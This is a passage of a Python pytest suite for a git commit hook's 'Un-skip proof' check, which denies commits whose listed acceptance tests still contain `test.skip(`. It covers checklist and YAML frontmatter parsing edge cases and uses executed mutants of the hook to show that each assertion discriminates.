        stripped = line.strip()
        if in_doc:
            if stripped.endswith('"""'):
                in_doc = False
            continue
        if stripped.startswith('"""'):
            if not (len(stripped) > 3 and stripped.endswith('"""')):
                in_doc = True
            continue
        if stripped.startswith("#"):
            continue
        kept.append(line)
    return "\n".join(kept)


def _resolver_derives_a_path(hook_src: str) -> bool:
    """True when the test-artifacts resolver invents a path from cwd instead of
    returning None when the env var is unset."""
    return "cwd" in _code_only(_function_source(hook_src, "_test_artifacts"))


def test_unskip_test_artifacts_resolver_has_no_cwd_fallback() -> None:
    src = _hook_source()
    resolver = _function_source(src, "_test_artifacts")
    assert "ULTRACODE_TEST_ARTIFACTS" in resolver
    # No cwd is even in scope: unset must resolve to None, out of scope.
    assert resolver.splitlines()[0] == "def _test_artifacts() -> Path | None:"
    assert not _resolver_derives_a_path(src)
    assert "return None" in _code_only(resolver)
    # Anti-vacuous: the sibling resolver DOES carry the fallback shape this one
    # must not, so the check is discriminating rather than trivially true.
    assert "cwd" in _code_only(_function_source(src, "_impl_artifacts"))


def test_unskip_unreadable_checklist_denies(tmp_path: Path) -> None:
    # The staged blob is CLEAN: absent the read failure this commit is allowed,
    # so the deny can only come from the unreadable checklist.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )
    checklist = tests_root / _CHECKLIST_NAME
    checklist.write_bytes(b"\xff\xfe not decodable \x00\x9c")

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    reason = _reason(out)
    assert "Un-skip proof" in reason and "could not be read" in reason
    assert "Empty-index guard" not in reason

    # Second unreadable shape, exercised only where file modes actually bite
    # (a root runner ignores them, and a conditional beats a silent skip).
    checklist.write_text(_checklist_body(_ACCEPTANCE_REL))
    checklist.chmod(0o000)
    if not os.access(checklist, os.R_OK):
        code, out = _run_hook(
            _commit_event(repo), repo, _production_env(impl, tests_root)
        )
        assert code == 2
        assert "could not be read" in _reason(out)
    checklist.chmod(0o644)


def test_unskip_git_show_failure_denies_naming_failure(tmp_path: Path) -> None:
    # The checklist names a file that is not in the index at all, so the staged
    # read cannot answer. Something else IS staged, so the empty-index clause
    # passes and this deny is unambiguously the staged-read failure.
    missing = "tests/acceptance/missing.spec.ts"
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"story.txt": "story work"},
        checklist=_checklist_body(missing),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    reason = _reason(out)
    assert "Un-skip proof" in reason
    assert "git show :" in reason and missing in reason  # names the failure
    assert "Empty-index guard" not in reason


def test_unskip_checklist_with_no_test_files_is_inert(tmp_path: Path) -> None:
    # A real production story that ships no acceptance-test file (documentation,
    # a refactor): its checklist enumerates nothing, and that is not a fault.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"docs/notes.md": "prose only\n"},
        checklist="# Acceptance checklist for STORY-1\n\nNo acceptance tests: docs only.\n",
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0, "a doc-only story must not be blocked by the un-skip proof"
    assert out is None


# --- Executed mutants of the un-skip clause ---------------------------------
# One mutation per branch, each on a COPY of the hook under tmp_path, each
# proving the branch it neuters is the thing producing the behavior above.

_UNSKIP_TOKEN_TEST = "        if _SKIP_TOKEN in blob:"
_UNSKIP_DENY = "    if still_skipped:\n        _deny(\n"
_UNSKIP_NO_CHECKLIST = (
    "    if not checklist.is_file():\n"
    "        return  # no acceptance tests for this story: nothing to prove"
)
_UNSKIP_NO_FILES = (
    "    if not files:\n"
    "        return  # checklist names no acceptance-test file (doc-only story)"
)
_UNSKIP_UNREADABLE = "    except (OSError, UnicodeDecodeError):\n        _deny(\n"
_UNSKIP_UNREADABLE_STAGED = "        if not readable:\n            _deny(\n"
_TEST_ARTIFACTS_DEF = "def _test_artifacts() -> Path | None:"
_TEST_ARTIFACTS_TAIL = (
    '    env = os.environ.get("ULTRACODE_TEST_ARTIFACTS")\n'
    "    if env:\n"
    "        return Path(env)\n"
    "    return None"
)
_TEST_ARTIFACTS_CALL = "    tests_root = _test_artifacts()"


def _write_mutant_multi(tmp_path: Path, name: str, edits: list[tuple[str, str]]) -> Path:
    """Copy the shipped hook, apply several textual edits that together make ONE
    behavioral change, return the copy."""
    src = _hook_source()
    for old, new in edits:
        assert old in src, f"mutation anchor drifted out of the hook: {name}"
        src = src.replace(old, new, 1)
    path = tmp_path / f"mutant_{name}.py"
    path.write_text(src, encoding="utf-8")
    return path


def test_mutant_bare_skip_substring_reds_clean_acceptance_commit(tmp_path: Path) -> None:
    """Twin: widen the match from the `test.skip(` token to the bare substring
    `skip`. The clean blob then denies, so the allow-path assertion reds — which
    is what proves that assertion pins the token rather than passing because the
    clause never ran."""
    mutant = _write_mutant(
        tmp_path, "bare_skip", _UNSKIP_TOKEN_TEST, '        if "skip" in blob:'
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 2, "the allow-path assertion must red when the match widens"
    assert "Un-skip proof" in _reason(out)


def test_mutant_unskip_note_instead_of_deny_allows_skipped_commit(tmp_path: Path) -> None:
    """Twin: swap the deny for the out-of-scope note-and-return path. The
    freshly added, still-skipped blob is then allowed and both deny assertions
    red."""
    mutant = _write_mutant(
        tmp_path,
        "unskip_note",
        _UNSKIP_DENY,
        '    if still_skipped:\n        _note("mutant: note instead of deny")\n'
        "        return\n        _deny(\n",
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 0, "both staged-marker deny assertions must red"
    assert out is None


def test_mutant_missing_checklist_denies_reds_light_profile_commit(tmp_path: Path) -> None:
    """Twin: fail closed when the checklist is absent instead of going inert.
    The lighter profile's commit then denies, reddening exactly that inertness
    assertion."""
    mutant = _write_mutant(
        tmp_path,
        "checklist_missing_deny",
        _UNSKIP_NO_CHECKLIST,
        '    if not checklist.is_file():\n        _deny("mutant: missing checklist")',
    )
    repo, impl, tests_root = _production_repo(
        tmp_path, staged={"story.txt": "story work"}, checklist=None
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 2, "the checklist-missing inertness assertion must red"
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_mutant_diffwise_unskip_allows_readded_marker(tmp_path: Path) -> None:
    """Twin: re-read the clause diff-wise — deny only when a marker present in
    HEAD survives into the index. The re-add is then allowed (that assertion
    reds) while the marker-absent control stays green, which is precisely the
    misreading the pair exists to catch."""
    mutant = _write_mutant(
        tmp_path,
        "diffwise",
        "        if _SKIP_TOKEN in blob:\n            still_skipped.append(rel)",
        "        head = subprocess.run(\n"
        '            ["git", "show", f"HEAD:{rel}"],\n'
        "            cwd=cwd or None, capture_output=True, text=True, timeout=10,\n"
        "        )\n"
        "        if _SKIP_TOKEN in blob and _SKIP_TOKEN in head.stdout:\n"
        "            still_skipped.append(rel)",
    )
    readd_repo, readd_impl, readd_root = _production_repo(
        tmp_path / "readd",
        committed={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )
    code, out = _run_mutant_hook(
        mutant,
        _commit_event(readd_repo),
        readd_repo,
        _production_env(readd_impl, readd_root),
    )
    assert code == 0, "the re-add deny assertion must red under a diff-wise reading"
    assert out is None

    control_repo, control_impl, control_root = _production_repo(
        tmp_path / "control",
        committed={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE + "// one more assertion\n"},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )
    code, _ = _run_mutant_hook(
        mutant,
        _commit_event(control_repo),
        control_repo,
        _production_env(control_impl, control_root),
    )
    assert code == 0, "the marker-absent control stays green: it isolates nothing alone"


def test_mutant_test_artifacts_cwd_fallback_reds_env_unset_inertness(tmp_path: Path) -> None:
    """Twin: give the test-artifacts resolver the cwd-derived fallback its
    sibling carries. The env-unset commit then resolves a root, finds the
    planted checklist, and denies — reddening both the inertness assertion and
    the source-shape one."""
    edits = [
        (_TEST_ARTIFACTS_DEF, "def _test_artifacts(cwd: str | None) -> Path | None:"),
        (
            _TEST_ARTIFACTS_TAIL,
            '    env = os.environ.get("ULTRACODE_TEST_ARTIFACTS")\n'
            "    if env:\n"
            "        return Path(env)\n"
            "    if cwd:\n"
            '        return Path(cwd) / "_bmad-output" / "test-artifacts"\n'
            "    return None",
        ),
        (_TEST_ARTIFACTS_CALL, "    tests_root = _test_artifacts(cwd)"),
    ]
    mutant = _write_mutant_multi(tmp_path, "cwd_fallback", edits)
    repo, impl, _ = _env_unset_repo(tmp_path)

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 2, "the env-unset inertness assertion must red under a fallback"
    assert "Un-skip proof" in _reason(out)
    # ...and the source-shape assertion reds on sight of the same mutation.
    assert _resolver_derives_a_path(mutant.read_text(encoding="utf-8"))

    # The pre-existing green-story regression test plants no checklist, so under
    # this same mutation it goes inert for want of one and stays green. It is a
    # live regression witness, not a twin.
    plain_repo, plain_impl = _green_story_repo(tmp_path / "plain", stage=True)
    code, out = _run_mutant_hook(
        mutant,
        _commit_event(plain_repo),
        plain_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(plain_impl)},
    )
    assert code == 0
    assert out is None


def test_mutant_unreadable_checklist_note_allows_commit(tmp_path: Path) -> None:
    """Twin: turn the unreadable-checklist deny into the inert note. Only the
    unreadable-checklist assertion reds."""
    mutant = _write_mutant(
        tmp_path,
        "unreadable_note",
        _UNSKIP_UNREADABLE,
        "    except (OSError, UnicodeDecodeError):\n"
        '        _note("mutant: note instead of deny")\n        return\n        _deny(\n',
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )
    (tests_root / _CHECKLIST_NAME).write_bytes(b"\xff\xfe not decodable \x00\x9c")

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 0, "the unreadable-checklist deny assertion must red"
    assert out is None


def test_mutant_git_show_failure_treated_as_empty_allows_commit(tmp_path: Path) -> None:
    """Twin: read an unanswerable `git show :<path>` as an empty blob and carry
    on. Only the staged-read-failure assertion reds."""
    mutant = _write_mutant(
        tmp_path,
        "git_show_empty",
        _UNSKIP_UNREADABLE_STAGED,
        "        if not readable:\n            continue\n            _deny(\n",
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"story.txt": "story work"},
        checklist=_checklist_body("tests/acceptance/missing.spec.ts"),
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 0, "the staged-read-failure deny assertion must red"
    assert out is None


def test_mutant_deny_on_empty_test_file_list_reds_doc_only_commit(tmp_path: Path) -> None:
    """Twin: fail closed when the checklist enumerates no acceptance-test file.
    The doc-only story's commit then denies — which is also why that case is
    inert in the first place: every documentation and refactor commit would
    otherwise brick."""
    mutant = _write_mutant(
        tmp_path,
        "no_files_deny",
        _UNSKIP_NO_FILES,
        '    if not files:\n        _deny("mutant: checklist names no test file")',
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"docs/notes.md": "prose only\n"},
        checklist="# Acceptance checklist for STORY-1\n\nNo acceptance tests: docs only.\n",
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 2, "the doc-only inertness assertion must red"
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


# --- Un-skip proof: the checklist's `generatedTestFiles` list -----------------
# TEA's ATDD lists the test files it scaffolded in the checklist frontmatter, and
# cites cases in its tables as `file::case`, often by bare file name. When that
# list names a test file it is the whole set the clause reads; the body is
# scanned only when the list is absent or names none. A list that is there but
# cannot be read as a list denies.

_LISTED_TABLE = (
    "| Test (file::case) | Primary |\n"
    "| --- | --- |\n"
    "| `login.spec.ts::logs the user in` | **yes** |\n"
)


def _listed_checklist(value: str, body: str = _LISTED_TABLE, extra: str = "") -> str:
    """A checklist in the shape TEA's ATDD writes: frontmatter whose
    `generatedTestFiles` is `value` (the text after the key, newlines kept),
    then a body citing cases by bare `file::case`."""
    return (
        "---\n"
        "stepsCompleted: ['step-04c-aggregate']\n"
        "storyKey: 'STORY-1'\n"
        f"generatedTestFiles:{value}\n"
        f"{extra}"
        "---\n\n# ATDD Checklist - STORY-1\n\n" + body
    )


_LISTED_BLOCK = f"\n  - '{_ACCEPTANCE_REL}'"


def test_unskip_listed_files_ignore_bare_file_case_references(tmp_path: Path) -> None:
    # The reported defect: every listed file is staged clean, and the body cites
    # a case by bare file name, which `git show :` cannot read.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_listed_checklist(_LISTED_BLOCK),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0, "a bare file::case reference must not deny a listed, clean file"
    assert out is None

    # Control: the same body with no frontmatter is scanned whole, and the
    # bare name is exactly what the scan hands `git show :`.
    (tests_root / _CHECKLIST_NAME).write_text(f"- `{_ACCEPTANCE_REL}`\n" + _LISTED_TABLE)
    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))
    assert code == 2
    assert "git show :login.spec.ts" in _reason(out)


def test_unskip_listed_file_still_skipped_denies(tmp_path: Path) -> None:
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_listed_checklist(_LISTED_BLOCK),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    reason = _reason(out)
    assert "Un-skip proof" in reason and _ACCEPTANCE_REL in reason
    assert "still contains `test.skip(`" in reason


def test_unskip_listed_file_not_staged_denies_naming_the_list(tmp_path: Path) -> None:
    missing = "tests/acceptance/missing.spec.ts"
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"story.txt": "story work"},
        checklist=_listed_checklist(f"\n  - '{missing}'"),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    reason = _reason(out)
    assert f"git show :{missing}" in reason
    assert f"generatedTestFiles list of {_CHECKLIST_NAME}" in reason
    assert "Empty-index guard" not in reason


def test_unskip_listed_files_leave_input_documents_unread(tmp_path: Path) -> None:
    # A test the story only read (listed in inputDocuments, cited in the body)
    # may be skipped for reasons of its own, such as a later story's scaffold.
    other = "tests/acceptance/later-story.spec.ts"
    repo, impl, tests_root = _production_repo(
        tmp_path,
        committed={other: _SKIPPED_ACCEPTANCE},
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_listed_checklist(
            _LISTED_BLOCK,
            body=_LISTED_TABLE + f"\nSee also `{other}`.\n",
            extra=f"inputDocuments:\n  - '{other}'\n",
        ),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0, "only the listed files are the story's acceptance tests"
    assert out is None


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param(f"\n  - '{_ACCEPTANCE_REL}'", [_ACCEPTANCE_REL], id="block-single-quoted"),
        pytest.param(f'\n  - "{_ACCEPTANCE_REL}"', [_ACCEPTANCE_REL], id="block-double-quoted"),
        pytest.param(f"\n  - {_ACCEPTANCE_REL}", [_ACCEPTANCE_REL], id="block-plain"),
        pytest.param(f"\n- '{_ACCEPTANCE_REL}'", [_ACCEPTANCE_REL], id="block-indentless"),
        pytest.param(
            f" # scaffolded\n  # API first\n  - '{_ACCEPTANCE_REL}' # red phase",
            [_ACCEPTANCE_REL],
            id="comments",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL}'] # one file", [_ACCEPTANCE_REL], id="flow-trailing-comment"
        ),
        pytest.param(f" ['{_ACCEPTANCE_REL}']", [_ACCEPTANCE_REL], id="flow-one-line"),
        pytest.param(
            f"\n  [\n    '{_ACCEPTANCE_REL}',\n  ]", [_ACCEPTANCE_REL], id="flow-multi-line"
        ),
        pytest.param(
            f" [\n  '{_ACCEPTANCE_REL}',\n]", [_ACCEPTANCE_REL], id="flow-closed-at-column-0"
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (AC #3)']", [_ACCEPTANCE_REL], id="flow-hash-in-note"
        ),
        pytest.param(
            f"\n  - '{_ACCEPTANCE_REL} (cases appended)'", [_ACCEPTANCE_REL], id="with-note"
        ),
        pytest.param(
            f"\n  - '{{project-root}}/{_ACCEPTANCE_REL}'",
            [f"{{project-root}}/{_ACCEPTANCE_REL}"],
            id="project-root",
        ),
        pytest.param(
            f"\n  - 'src/client.rs (#[cfg(test)] mod tests)'\n  - '{_ACCEPTANCE_REL}'",
            [_ACCEPTANCE_REL],
            id="non-js-entry-beside",
        ),
    ],
)
def test_unskip_listed_file_shapes_are_read(
    tmp_path: Path, guard_module, value: str, expected: list[str]
) -> None:
    # The reader's own result is what proves it parsed the shape: the body names
    # no path, but a reader that read nothing would fall back to scanning the
    # whole text, find the path in the frontmatter and deny all the same.
    checklist = _listed_checklist(value, body="No paths in the body.\n")
    assert guard_module._listed_test_files(checklist) == expected
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=checklist,
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    assert _ACCEPTANCE_REL in _reason(out)


# More listed files, for the lists whose second entry shares a line with a
# first entry whose note holds a `#`.
_SESSION_REL = "tests/acceptance/session.spec.ts"
_LOGOUT_REL = "tests/acceptance/logout.spec.ts"


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (AC #3 cases appended)', '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="flow-one-line",
        ),
        pytest.param(
            f"\n  [\n    '{_ACCEPTANCE_REL} (AC #3)', '{_SESSION_REL}',\n  ]",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="flow-multi-line",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (AC #3 cases appended)', '{_SESSION_REL}',\n"
            f"    '{_LOGOUT_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL, _LOGOUT_REL],
            id="flow-wrapped",
        ),
        pytest.param(
            f"\n- '{_ACCEPTANCE_REL} (AC\n#3)'\n- '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-quoted-over-two-lines-at-column-0",
        ),
        pytest.param(
            f"\n- {_ACCEPTANCE_REL} (AC 2, 'til done)\n# - {_LOGOUT_REL}\n- '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-plain-apostrophe-then-comment-at-column-0",
        ),
        pytest.param(
            f"\n  - &files ['{_ACCEPTANCE_REL} (AC #3)', '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="anchor-before-nested-flow",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (note ]\n#3)', '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="key-line-flow-quoted-over-two-lines-at-column-0",
        ),
    ],
)
def test_unskip_listed_entry_after_a_hash_note_denies(
    tmp_path: Path, guard_module, value: str, expected: list[str]
) -> None:
    # A `#` inside a quoted note starts no comment, on the note's own line or the
    # line it runs onto, and an apostrophe in a plain note opens no quote that
    # would keep the comment after it. So the entry after the note is still
    # listed. Here that entry is the one left skipped.
    checklist = _listed_checklist(value, body="No paths in the body.\n")
    assert guard_module._listed_test_files(checklist) == expected
    staged = {rel: _CLEAN_ACCEPTANCE for rel in expected}
    staged[_SESSION_REL] = _SKIPPED_ACCEPTANCE
    repo, impl, tests_root = _production_repo(tmp_path, staged=staged, checklist=checklist)

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    assert f"the staged content of {_SESSION_REL} still contains" in _reason(out)


def test_unskip_listed_hash_note_with_every_file_clean_is_allowed(
    tmp_path: Path, guard_module
) -> None:
    # The one-line list Prettier keeps for a short value is valid YAML, so it is
    # read, not denied as an unclosed `[` list.
    checklist = _listed_checklist(
        f" ['{_ACCEPTANCE_REL} (AC #3 cases appended)', '{_SESSION_REL}']",
        body="No paths in the body.\n",
    )
    assert guard_module._listed_test_files(checklist) == [_ACCEPTANCE_REL, _SESSION_REL]
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE, _SESSION_REL: _CLEAN_ACCEPTANCE},
        checklist=checklist,
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0, "a valid list whose files are all staged clean must not deny"
    assert out is None


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (the ''smoke'' cases #3)', '{_SESSION_REL}',\n"
            f"    '{_LOGOUT_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL, _LOGOUT_REL],
            id="single-quote-escaped",
        ),
        pytest.param(
            f' ["{_ACCEPTANCE_REL} (say \\" #3)", \'{_SESSION_REL}\',\n'
            f"    '{_LOGOUT_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL, _LOGOUT_REL],
            id="double-quote-escaped",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (note\n    #3)', '{_SESSION_REL}',\n    '{_LOGOUT_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL, _LOGOUT_REL],
            id="quoted-over-two-lines",
        ),
        pytest.param(
            f" [{_ACCEPTANCE_REL} (it's appended), '{_SESSION_REL} (AC #3)', '{_LOGOUT_REL}',\n"
            "  ]",
            [_ACCEPTANCE_REL, _SESSION_REL, _LOGOUT_REL],
            id="plain-apostrophe",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL}', # was {_LOGOUT_REL}\n    '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="flow-comment-between-entries",
        ),
        pytest.param(
            f"\n  - '{_ACCEPTANCE_REL}' # was {_LOGOUT_REL}\n  - '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-trailing-comment",
        ),
        pytest.param(
            f"\n- '{_ACCEPTANCE_REL} (AC\n#3)'\n- '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-quoted-over-two-lines-at-column-0",
        ),
        pytest.param(
            # What yaml.dump(width=53) writes for this list.
            f"\n- '{_ACCEPTANCE_REL} (cases appended for AC\n  #3)'\n- {_SESSION_REL}",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-quoted-over-two-lines",
        ),
        pytest.param(
            f"\n- '{_ACCEPTANCE_REL} (AC\n3)'\n- '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-quoted-over-two-lines-no-hash-at-column-0",
        ),
        pytest.param(
            f"\n- '{_ACCEPTANCE_REL} (cases appended for\n  AC 3)'\n- {_SESSION_REL}",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-quoted-over-two-lines-no-hash",
        ),
        pytest.param(
            f"\n- {_ACCEPTANCE_REL} (AC 2, 'til done)\n# - {_LOGOUT_REL}\n- '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-plain-apostrophe-then-comment-at-column-0",
        ),
        pytest.param(
            f"\n  - {_ACCEPTANCE_REL} (AC 2, 'til done)\n  # - '{_LOGOUT_REL}'\n"
            f"  - '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-plain-apostrophe-then-comment",
        ),
        pytest.param(
            f"\n  - {_ACCEPTANCE_REL} (AC 2, 'til done) # was {_LOGOUT_REL}\n"
            f"  - '{_SESSION_REL}'",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="block-plain-apostrophe-then-trailing-comment",
        ),
        pytest.param(
            f"\n  - &files ['{_ACCEPTANCE_REL} (AC #3)', '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="anchor-before-nested-flow",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL} (note ]\n#3)', '{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="key-line-flow-quoted-over-two-lines-at-column-0",
        ),
        pytest.param(
            f" ['{_ACCEPTANCE_REL}',\n'{_SESSION_REL}']",
            [_ACCEPTANCE_REL, _SESSION_REL],
            id="flow-entry-at-column-0",
        ),
    ],
)
def test_unskip_listed_reader_strips_only_comments(
    guard_module, value: str, expected: list[str]
) -> None:
    # A `#` starts a comment only after whitespace and outside a quoted scalar,
    # whatever quote escapes, line breaks or plain apostrophes come before it,
    # and a line a quoted entry or an open `[` list runs onto, even at column
    # 0, continues it. PyYAML reads each of these values as the expected entries.
    assert guard_module._listed_test_files(_listed_checklist(value)) == expected


def test_unskip_listed_reader_stops_at_the_next_key_after_a_wrapped_flow_entry(
    guard_module,
) -> None:
    # Inside a `[` list a line break is only whitespace, so the `'` that starts
    # the line a plain entry wraps onto opens no quote, and the key after the
    # list still ends it. PyYAML reads the two entries and a separate key.
    checklist = _listed_checklist(
        f" [{_ACCEPTANCE_REL} (AC\n  'til done), {_SESSION_REL}]",
        extra="inputDocuments:\n  - 'docs/prd.md'\n",
    )
    assert guard_module._listed_test_files(checklist) == [_ACCEPTANCE_REL, _SESSION_REL]


@pytest.mark.parametrize(
    ("value", "extra", "problem"),
    [
        pytest.param(f" '{_ACCEPTANCE_REL}'", "", "its value is not a list", id="scalar"),
        pytest.param(
            f"\n  [\n    '{_ACCEPTANCE_REL}',\n", "", "not closed by `]`", id="unclosed-flow"
        ),
        pytest.param(
            f"\n  - '{_ACCEPTANCE_REL}'\n  {_ACCEPTANCE_REL}", "", "not a `- ` item",
            id="stray-line",
        ),
        pytest.param(
            _LISTED_BLOCK, f"generatedTestFiles:{_LISTED_BLOCK}\n", "more than once",
            id="duplicate-key",
        ),
    ],
)
def test_unskip_malformed_listed_files_denies(
    tmp_path: Path, value: str, extra: str, problem: str
) -> None:
    # The staged blob is clean and the body names it in full, so a scan of the
    # body would allow this commit: the deny can only come from the list.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_listed_checklist(value, body=f"`{_ACCEPTANCE_REL}`\n", extra=extra),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    reason = _reason(out)
    assert "Un-skip proof" in reason and "generatedTestFiles" in reason
    assert "cannot be read" in reason and problem in reason


@pytest.mark.parametrize(
    "value",
    [
        pytest.param(" []", id="empty"),
        pytest.param("\n  - 'src/client.rs (#[cfg(test)] mod tests)'", id="no-js-test"),
    ],
)
def test_unskip_listed_files_naming_no_test_file_fall_back_to_scan(
    tmp_path: Path, guard_module, value: str
) -> None:
    # TEA starts the list as `[]`; a run that stopped before filling it, or a
    # stack whose tests are not JS, must not turn the clause off. The reader
    # reads the list as empty, not as absent.
    checklist = _listed_checklist(value, body=f"- `{_ACCEPTANCE_REL}`\n")
    assert guard_module._listed_test_files(checklist) == []
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=checklist,
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    assert _ACCEPTANCE_REL in _reason(out)


def test_unskip_listed_reader_returns_none_without_frontmatter_key(guard_module) -> None:
    read = guard_module._listed_test_files
    assert read(_checklist_body(_ACCEPTANCE_REL)) is None  # no frontmatter
    assert read("---\nstoryKey: 'STORY-1'\n---\n`a.spec.ts`\n") is None  # no key
    assert read(f"---\ngeneratedTestFiles:{_LISTED_BLOCK}\n") is None  # never closed
    assert read(f"---\ngeneratedTestFiles:{_LISTED_BLOCK}\n---\n") == [_ACCEPTANCE_REL]


# --- Executed mutants of the generatedTestFiles reading ----------------------

_UNSKIP_ENTRIES = "    entries = listed or _checklist_test_files(text)"
_UNSKIP_MALFORMED = "    except ValueError as problem:\n        _deny(\n"


def test_mutant_scan_only_reds_bare_reference_commit(tmp_path: Path) -> None:
    """Twin: ignore the list and scan the whole text, as 3.0.0 did. The bare
    `file::case` reference then denies the clean commit."""
    mutant = _write_mutant(
        tmp_path, "scan_only", _UNSKIP_ENTRIES, "    entries = _checklist_test_files(text)"
    )
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_listed_checklist(_LISTED_BLOCK),
    )

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, _production_env(impl, tests_root)
    )

    assert code == 2, "the bare-reference allow assertion must red"
    assert "git show :login.spec.ts" in _reason(out)


